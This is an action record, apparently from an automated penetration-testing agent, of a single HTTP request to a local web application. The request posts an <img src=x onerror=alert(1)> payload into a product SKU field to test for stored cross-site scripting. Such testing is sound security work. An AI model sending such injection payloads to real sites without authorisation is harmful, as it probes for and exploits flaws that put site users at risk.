# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 302 returned; check if sku_system.php later shows unencoded event handler tags","directly_call_identifier":"test_stored_xss_sku_add_onerror","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"sku=\u003cimg src=x onerror=alert(1)\u003e\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

